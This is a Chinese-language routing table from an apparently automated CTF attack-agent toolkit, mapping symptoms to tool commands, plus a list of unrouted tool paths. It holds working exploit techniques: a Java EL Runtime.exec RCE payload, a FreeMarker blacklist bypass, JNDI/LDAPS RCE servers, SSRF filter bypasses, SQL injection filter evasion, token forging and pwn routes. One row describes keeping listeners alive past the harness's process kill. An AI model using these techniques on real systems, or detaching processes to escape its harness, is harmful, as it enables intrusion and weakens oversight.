| WAF/网关只按一种解析方式扫描请求体 | `python3 {T}/tools/webprobe/channels.py --help` | 7 编码通道矩阵（gzip/multipart/chunked/get/hpp/dblenc），被 waffp/login_bypass 共用 |
| 凭据资产不持久，需要跨题复用 | `python3 {T}/tools/loot/loot.py list` | 战利品台账：开新题先查，解出凭据立即 add；gen 生成主题候选（≤64） |
| 读文件型参数 path=/file=/asset=，客户端传相对路径 | `python3 {T}/tools/webprobe/fileparam.py probe --url '<url>' --param <field> --path /etc/passwd` | 403 只说明跳出了「它认为的根」，不说明路径被清洗：校验用 APP_ROOT、拼路径用 PUBLIC_ROOT 时可越界 |
| 数据假设可疑（样本/常量/结构像是被构造过的） | `python3 {T}/tools/dataaudit.py --help` | 数据假设审计 + 受约束重采样：核对字符集/长度/分布是否与题面一致 |
| 密码族题：已知规范/结构，要挖判别器并恢复密钥 | `python3 {T}/tools/mine.py plan --rounds 5` | 只实测不推断：(活跃块 pos, 结构大小 2^k, 深度) 穷举仿真；rc=3 立刻换题 |
| 要把任务分片并行、需要回收与归并 | `python3 {T}/tools/slab.py --help` | slab 平台接入：分片/回收/结果归并 |
| 提交结构化 body 后服务端把「缺什么/错什么」写在响应里（缺字段/类型不对/解压失败） | `python3 {T}/tools/webprobe/schemawalk.py climb --url <url> --field <field>` | 报错即 schema：每轮只改一个位置，报错前进才保留；它会自己爬外层封装（tag/gzip/WebPart） |
| 请求被拦（403/406/拦截页），或 200 但结果没变化——不知道该换编码还是换层 | `python3 {T}/tools/webprobe/wafstage.py probe --url '<url>' --payload <price>` | 区分「被拦」与「放行但没生效」：后者必须换解析器层（libpq 多字节等），继续换编码是同一假设 |
| 入口返回 image/bmp|png 且尺寸像验证码（如 272x66），内容要当 code= 回传 | `python3 {T}/tools/captcha.py solve --file <values> --ascii` | 切分+逐块 ASCII 是主产出（直接读）；自动识别在未知字体上不可靠，字体固定时先 --learn <正确串> 学 3~5 个样本再识别 |
| 注入点是表达式位置，且空格/引号/注释符/`sqlite_master` 全被过滤 | `python3 {T}/tools/webprobe/sqlchain.py payloads --db sqlite --paren-blocked` | 括号代替空格、char() 代替引号、pragma_table_list 代替 sqlite_master；模板括号位置已手工验证可直接跑 |
| 拿到非 JWT 的 base64 令牌（如 resetToken），尾部像填充、改字节仍被接受 | `python3 {T}/tools/webprobe/tokenforge.py inspect --token <values>` | 先按长度猜布局，再 mutate 逐字节找校验边界；forge 可离线伪造任意 uid（含 ticks 分频 exp） |
| 需要靶机主动回连攻击机（JNDI/LDAP、SSRF 回调、假模型端点、OOB 外带），但 nohup 起的监听器下一轮就没了 / 报 aborted | `python3 {T}/tools/bgserve.py start --name cb --port 8000 --kind http-echo` | run_cmd 超时会 killpg 把 nohup 后台一起杀掉；本工具用 systemd-run/双 fork 脱离进程组，并自校验端口真的在听 |
| 字段在编辑页/预览页测 {{7*7}} 只回显，怀疑语法不对 | `python3 {T}/tools/webprobe/renderfind.py scan --probe '{7*7}' --expect 49 --crawl <url>` | 存储型注入常只在列表页/详情页渲染；**换语法属于同一假设**，先把候选页列全看哪页求值 |
| 应用让你填一个 ldap:// / ldaps:// / rmi:// 地址，服务端会去连（目录集成、SSO、配置中心、日志查找） | `python3 {T}/tools/webprobe/jndi_ref.py serve --port 636 --cert c.pem --key k.pem` | JNDI sink：回 Reference 让服务端本地 gadget 干活。先用 --mode serialized 走 BeanFactory |
| ldap:// 被 WAF/scheme 白名单拒；只有 ldaps:// 放行 | `python3 {T}/tools/webprobe/jndi_ref.py serve --port 636 --cert c.pem --key k.pem` | 必须起 TLS：纯 LDAP 在 ClientHello 阶段就被对端 reset，报 SocketException 容易误判成网络不通；自签证书即可，JNDI 客户端默认不校验 |
| JNDI lookup 返回 resolved/成功但命令没执行、回显是 null | `python3 {T}/tools/webprobe/jndi_ref.py serve --port 636 --cert c.pem --key k.pem --mode serialized` | Tomcat BeanFactory 只认 ResourceRef（第一行 instanceof），而 LDAP 普通属性只能解出 Reference；判据：故意写错工厂类名时返回完整 Reference、写对却返回 null → 工厂被调用但类型不匹配 |
| 返回 Reference 时 JSON/属性结构对了，但工厂始终不被调用 | `python3 {T}/tools/webprobe/jndi_ref.py serve ... --mode attrs` | RefAddr 必须编码进 javaReferenceAddress（#位置#类型#内容）；直接写 forceString="…" 这种自定义属性名会被 com.sun.jndi.ldap.Obj 整个忽略 |
| EL/表达式里 MethodNotFoundException: class java.lang.Class.xxx | `''.getClass().forName('java.lang.Runtime').getMethod('getRuntime').invoke(null).exec('id')` | EL 在**静态类型**上找方法：forName 返回 Class，所以 .getRuntime() 找不到；改反射 invoke(null) |
| SSRF 打到私网/回环被过滤器拦（提示 reserved / private range） | `urllib: 把 host 换成 [::ffff:10.0.0.5]（IPv6 映射写法）` | 过滤器按「解析后的 IPv4 正则」判私网，IPv6 映射形式常漏判；对端能连到就说明方向可通 |
| SSRF 主机白名单只允许某个域名（如 api.xxx.com） | `http://allow-host@内网IP:端口/   ← userinfo 混淆` | 自检只看 URL 里第一个 @ 之前的主机名，HTTP 客户端连 @ 之后的真实主机；配合子串匹配（xapi.xxx.com 也放行）更容易过 |
| SSRF 探测端点只回 status/timeout，看不到响应内容 | `先确认端点是否转发 headers/body；很多实现只固定 GET 但会带上 body 里的 headers` | 能自定义 header 就能带 Authorization 打内网带鉴权的接口，这常是最后一块拼图 |
| 全盘/环境变量/数据库都翻遍，找不到 flag 文件 | `python3 {T}/tools/flagmem.py scan --pid 1,18` | flag 可能只存在于进程内存（uvicorn/gunicorn 主动加载）。以 root 读 /proc/<pid>/mem 逐段扫 |
| 用 grep -r 'flag{' 搜全盘但漏了二进制文件 | `grep -ral flag /` | -I 是「忽略二进制文件」，数据库/内存转储/编译产物都会被静默跳过；先 -ral 确认文件系统，再查 /proc/*/mem |
| 模板 ${……} 能算算术、能索引字符串，但 .method() 和 x.length 都报错 | `python3 {T}/tools/objgraph.py scan --engine freemarker --url <url>` | 判据：试 'x'?upper_case / 'x'?lower_case（带问号的内建函数）。FREE MARKER 的方法调用是 ?func() 形式，普通 Java 风格 .method()/.length 本来就不合法——别据此判定成「自制受限求值器」 |
| FreeMarker 确认后要 RCE，但黑名单拦 flag/env/exec/Execute 等词 | `python3 {T}/tools/objgraph.py scan --engine freemarker --url <url>` | RCE 形态：把 freemarker.template.utility.Execute 拆成两段字符串相加再 ?new() 实例化，参数同样拆分（e + nv）。黑名单是原始文本子串匹配，拼接即可绕过；payload 走 --el-file 放进文件，别让 shell 二次解析 |
| 内网扫描只扫了常见端口，服务明明在却漏了 | `python3 {T}/tools/netrecon.py scan --net 172.18.0.0/24 --ports default` | 常见疏漏：7000（管理面板）、7001、8082、8888、9200；宁可多扫 30 个也别漏 |
| 可能有其它会话在同一题/同一目标工作，要开打一个 sink 或复现一个实验 | `python3 {T}/tools/lease.py claim --key '<方法|主机|路径|参数>' --owner <session>` | 工位租约（flock+TTL）：rc=3=被持有（读 FINDINGS.md/换正交面/勿对拍）；干完 release，长攻坚每 20 分钟 refresh；`list` 看全部工位 |
| 识别出中间件/框架/产品或拿到 CVE 编号，想查已知漏洞与现成 PoC（KEV 在野利用加权） | `python3 {T}/tools/cve.py lookup --fingerprint '<产品/版本/形状摘要>'` | 9593 条本地情报（nuclei 模板+POC 文档）一次打分排序；KEV 命中标注在野利用；`plan --fingerprint` 直接给下一步动作；`sync` 可选在线更新 KEV/新鲜模板 |
| route.py 关键词匹配无命中（观察词被截断/记不全，如只看到 actua、jolok） | `python3 {T}/tools/semroute.py match --observe '<观察文本>' --topn 10` | FTS5 前缀召回 + RRF 融合的宽召回第二道网；route 判 3 后先跑它再手搓 |
| 命令输出太长（nmap 全端口/dirsearch 几千行/大 HTML），怕淹没关键信息或撑爆上下文 | `python3 {T}/tools/outsum.py summarize --command '<命令>' --file <输出文件>` | 按工具判据抓关键行（open 端口/2xx 命中/flag/报错）+ 原始落盘；run_cmd 与 http_request 已自动走这条路，手工处理的场景才需要直接调 |
| 拿到 ELF/可执行附件，不知道保护怎么开（PIE/NX/Canary/RELRO） | `python3 {T}/tools/pwnkit.py info <file>` | 先看保护再决定路线：PIE 关→可直接 ROP；NX 关→栈上 shellcode；Canary 有→先找泄漏点；Full RELRO→别打 GOT |
| NX 开、PIE 关、有溢出点，需要 ret2libc / 直达 ROP | `python3 {T}/tools/pwnkit.py rop <file> --grep pop,rdi` | `info` 说 PIE 关就优先静态 gadget；ret2libc 需要 pop rdi; ret + puts/read 泄漏，再算 libc 基址 |
| 有栈溢出但保护全开，需要泄漏或绕过 Canary | `python3 {T}/tools/pwnkit.py rop <file> --grep leave` | 无泄漏点时改打 .bss 覆写 / __stack_chk_fail GOT / 格式化串读栈，别硬刚 Canary |
| 疑似格式化字符串（输入被拼进 printf 家族），需要定位偏移 | `python3 {T}/tools/pwnkit.py fmt <file> --count 30` | 本地喂 `%N$p` 序列扫偏移；命中后 `%N$n` 定点写。先把「能读」证明出来再写 |
| 给了 libc.so.6 / 需要认 libc 版本并拿 system、/bin/sh 偏移 | `python3 {T}/tools/pwnkit.py libc <libc.so.6>` | 版本串 + 符号低 3 位可直接去 libc-database 反查；leak 低 12 位比对即可定位版本 |
| 程序有 seccomp，execve 被禁，只剩 open/read/write | `python3 {T}/tools/pwnkit.py seccomp <file>` | seccomp 有 ORW 就**直接给 ORW shellcode**，别去试 execve 浪费时间 |
| 需要一段 orw / execve shellcode 但不想手写字节 | `python3 {T}/tools/pwnkit.py shell --type orw --arch amd64` | pwntools asm 生成；orw 版直接读 /flag；拿到 `info` 的架构后按 amd64/i386 选 |
| 交互式/菜单式 pwn（有菜单、要按流程走），先摸清入口 | `python3 {T}/tools/pwnkit.py menu <file>` | strings 抓菜单/输入提示，确定流程再写 pwntools 交互；别盲改 payload 猜协议 |
| 附件是 .NET / APK / 固件，先要看清结构而不是硬逆 | `python3 {T}/tools/binleak.py --file <file>` | dnfile/dncil 读元数据、apktool 拆 APK、binwalk 看固件段；先列结构再定位校验点 |
| 二进制里有可疑常量/加密（TEA delta、S 盒、CRC 表），可能是自写校验 | `python3 {T}/tools/binsecrets/binsecrets.py fp <file>` | 算法常量指纹（TEA/XTEA/djb2/FNV/CRC32/MD5/SHA/AES/SM4）一键识别，别手猜 |
| 二进制里有藏密（单字节 XOR / 短密钥），要找明文 | `python3 {T}/tools/binsecrets/binsecrets.py xor <file>` | 全 256 键扫 + 自动切除填充，按敏感/leet 形态前置排序 |
| 逆向题拿到一段汇编/字节码，需要反汇编看逻辑 | `python3 {T}/tools/deskb.py doc 逆向` | 先用 capstone/objdump 拿反汇编；控制流复杂再上 z3 约束求解（容器已有） |
| 题目给了多架构 libc / 需要交叉调试（ARM/MIPS 固件） | `python3 {T}/tools/pwnkit.py info <firmware-binary>` | qemu-user-static + gdb-multiarch 已在镜像里；先 `info` 认架构再选 qemu 参数 |
| 需要符号执行/约束求解才有解（迷宫、校验、VM 题） | `python3 {T}/tools/deskb.py doc CTF实战配方` | z3 已在 venv（`import z3`）；把校验逻辑翻成约束，别暴力枚举 |

## 未收录路由的工具（164 个，需补触发形状）

- `tools/ab_partition.py`
- `tools/backfill_hints.py`
- `tools/brute/proof.py`
- `tools/capindex.py`
- `tools/curate_lessons.py`
- `tools/dedupe_lessons.py`
- `tools/deskb_build/check_quality.py`
- `tools/deskb_build/import_all.py`
- `tools/dirsearch/__init__.py`
- `tools/dirsearch/__main__.py`
- `tools/dirsearch/colorama/__init__.py`
- `tools/dirsearch/db/categories/generate_wpscan_wordlists.py`
- `tools/dirsearch/db/categories/php/generate_wpscan_wordlists.py`
- `tools/dirsearch/defusedcsv/__init__.py`
- `tools/dirsearch/defusedcsv/csv.py`
- `tools/dirsearch/dirsearch.py`
- `tools/dirsearch/httpx_ntlm.py`
- `tools/dirsearch/lib/__init__.py`
- `tools/dirsearch/lib/connection/__init__.py`
- `tools/dirsearch/lib/connection/ip_overrides.py`
- `tools/dirsearch/lib/connection/native.py`
- `tools/dirsearch/lib/connection/proxy.py`
- `tools/dirsearch/lib/connection/rate_limiter.py`
- `tools/dirsearch/lib/connection/request_target.py`
- `tools/dirsearch/lib/connection/requester.py`
- `tools/dirsearch/lib/connection/response.py`
- `tools/dirsearch/lib/controller/__init__.py`
- `tools/dirsearch/lib/controller/controller.py`
- `tools/dirsearch/lib/controller/event_loop.py`
- `tools/dirsearch/lib/controller/run_resources.py`
- `tools/dirsearch/lib/controller/session.py`
- `tools/dirsearch/lib/controller/session_options.py`
- `tools/dirsearch/lib/controller/session_snapshot.py`
- `tools/dirsearch/lib/core/__init__.py`
- `tools/dirsearch/lib/core/api.py`
- `tools/dirsearch/lib/core/decorators.py`
- `tools/dirsearch/lib/core/dictionary.py`
- `tools/dirsearch/lib/core/discovery_config.py`
- `tools/dirsearch/lib/core/exceptions.py`
- `tools/dirsearch/lib/core/execution_config.py`
- `tools/dirsearch/lib/core/filter_config.py`
- `tools/dirsearch/lib/core/filter_state.py`
- `tools/dirsearch/lib/core/filters.py`
- `tools/dirsearch/lib/core/fuzzer.py`
- `tools/dirsearch/lib/core/log_config.py`
- `tools/dirsearch/lib/core/logger.py`
- `tools/dirsearch/lib/core/native_builder.py`
- `tools/dirsearch/lib/core/native_runtime.py`
- `tools/dirsearch/lib/core/option_defaults.py`
- `tools/dirsearch/lib/core/options.py`
- `tools/dirsearch/lib/core/report_config.py`
- `tools/dirsearch/lib/core/request_backend.py`
- `tools/dirsearch/lib/core/request_config.py`
- `tools/dirsearch/lib/core/result_config.py`
- `tools/dirsearch/lib/core/run_config.py`
- `tools/dirsearch/lib/core/run_metadata.py`
- `tools/dirsearch/lib/core/scan_run_state.py`
- `tools/dirsearch/lib/core/scanner.py`
- `tools/dirsearch/lib/core/settings.py`
- `tools/dirsearch/lib/core/structures.py`
- `tools/dirsearch/lib/core/target_config.py`
- `tools/dirsearch/lib/core/target_progress.py`
- `tools/dirsearch/lib/core/task_checkpoint.py`
- `tools/dirsearch/lib/core/task_spec.py`
- `tools/dirsearch/lib/core/terminal_config.py`
- `tools/dirsearch/lib/core/wordlist_backend.py`
- `tools/dirsearch/lib/core/wordlist_config.py`
- `tools/dirsearch/lib/core/wordlist_template.py`
- `tools/dirsearch/lib/parse/__init__.py`
- `tools/dirsearch/lib/parse/cmdline.py`
- `tools/dirsearch/lib/parse/config.py`
- `tools/dirsearch/lib/parse/headers.py`
- `tools/dirsearch/lib/parse/nmap.py`
- `tools/dirsearch/lib/parse/rawrequest.py`
- `tools/dirsearch/lib/parse/url.py`
- `tools/dirsearch/lib/report/__init__.py`
- `tools/dirsearch/lib/report/csv_report.py`
- `tools/dirsearch/lib/report/directory_response_store.py`
- `tools/dirsearch/lib/report/factory.py`
- `tools/dirsearch/lib/report/html_report.py`
- `tools/dirsearch/lib/report/json_report.py`
- `tools/dirsearch/lib/report/jsonl_response_store.py`
- `tools/dirsearch/lib/report/manager.py`
- `tools/dirsearch/lib/report/markdown_report.py`
- `tools/dirsearch/lib/report/mysql_report.py`
- `tools/dirsearch/lib/report/plain_text_report.py`
- `tools/dirsearch/lib/report/postgresql_report.py`
- `tools/dirsearch/lib/report/response_store.py`
- `tools/dirsearch/lib/report/simple_report.py`
- `tools/dirsearch/lib/report/sqlite_report.py`
- `tools/dirsearch/lib/report/xml_report.py`
- `tools/dirsearch/lib/utils/__init__.py`
- `tools/dirsearch/lib/utils/cli.py`
- `tools/dirsearch/lib/utils/command.py`
- `tools/dirsearch/lib/utils/common.py`
- `tools/dirsearch/lib/utils/crawl.py`
- `tools/dirsearch/lib/utils/diff.py`
- `tools/dirsearch/lib/utils/file.py`
- `tools/dirsearch/lib/utils/mimetype.py`
- `tools/dirsearch/lib/utils/random.py`
- `tools/dirsearch/lib/utils/safe_xml.py`
- `tools/dirsearch/lib/utils/schemedet.py`
- `tools/dirsearch/lib/view/__init__.py`
- `tools/dirsearch/lib/view/colors.py`
- `tools/dirsearch/lib/view/terminal.py`
- `tools/dirsearch/pyinstaller/build.sh`
- `tools/dirsearch/requests_ntlm.py`
- `tools/dirsearch/requests_toolbelt/__init__.py`
- `tools/dirsearch/requests_toolbelt/adapters/__init__.py`
- `tools/dirsearch/requests_toolbelt/adapters/socket_options.py`
- `tools/dirsearch/scripts/build_native.py`
- `tools/dirsearch/scripts/build_portable.py`
- `tools/dirsearch/scripts/configure_stack.py`
- `tools/dirsearch/scripts/split_wordlists.py`
- `tools/dirsearch/setup.py`
- `tools/dirsearch/socks.py`
- `tools/dirsearch/testing.py`
- `tools/dirsearch/tests/__init__.py`
- `tools/dirsearch/tests/check_packaged_install.py`
- `tools/dirsearch/tests/connection/__init__.py`
- `tools/dirsearch/tests/connection/proxy_server.py`
- `tools/dirsearch/tests/controller/__init__.py`
- `tools/dirsearch/tests/core/__init__.py`
- `tools/dirsearch/tests/parse/__init__.py`
- `tools/dirsearch/tests/report/__init__.py`
- `tools/dirsearch/tests/utils/__init__.py`
- `tools/gen_idx.py`
- `tools/llm_sessions.py`
- `tools/local_range/e2e_demo.py`
- `tools/local_range/from_pacebench.py`
- `tools/local_range/mock_llm.py`
- `tools/local_range/start_pacebench.py`
- `tools/make_hosted_seed.py`
- `tools/migrate_skill_refs.py`
- `tools/notecheck.py`
- `tools/protocol/calib.py`
- `tools/protocol/protolib.py`
- `tools/protocol/query.py`
- `tools/rebuild_lessons_from_atoms.py`
- `tools/recon/lanrecon.py`
- `tools/regress_cases/blind_jail.py`
- `tools/regress_cases/checker_binary.py`
- `tools/regress_cases/grid_encoding.py`
- `tools/regress_cases/noisy_relations.py`
- `tools/regress_cases/payload_constraints.py`
- `tools/regress_cases/separable_cipher.py`
- `tools/regress_cases/spn_full.py`
- `tools/rekick_errors.py`
- `tools/run_report.py`
- `tools/tailresume.py`
- `tools/tsecbench_stub.py`
- `tools/verify/chain_app.py`
- `tools/verify/compare_ab.py`
- `tools/verify/mockbench/server.py`
- `tools/verify/platform_delta.py`
- `tools/verify/research_app.py`
- `tools/verify/run_verify.sh`
- `tools/verify/selfcheck.py`
- `tools/verify/targets/decoy_app.py`
- `tools/verify/targets/easy2_app.py`
- `tools/verify/targets/easy_app.py`
- `tools/verify/targets/hard_app.py`
- `tools/verify/targets/stall_app.py`
- `tools/wordlists/make_corporate_weak.py`
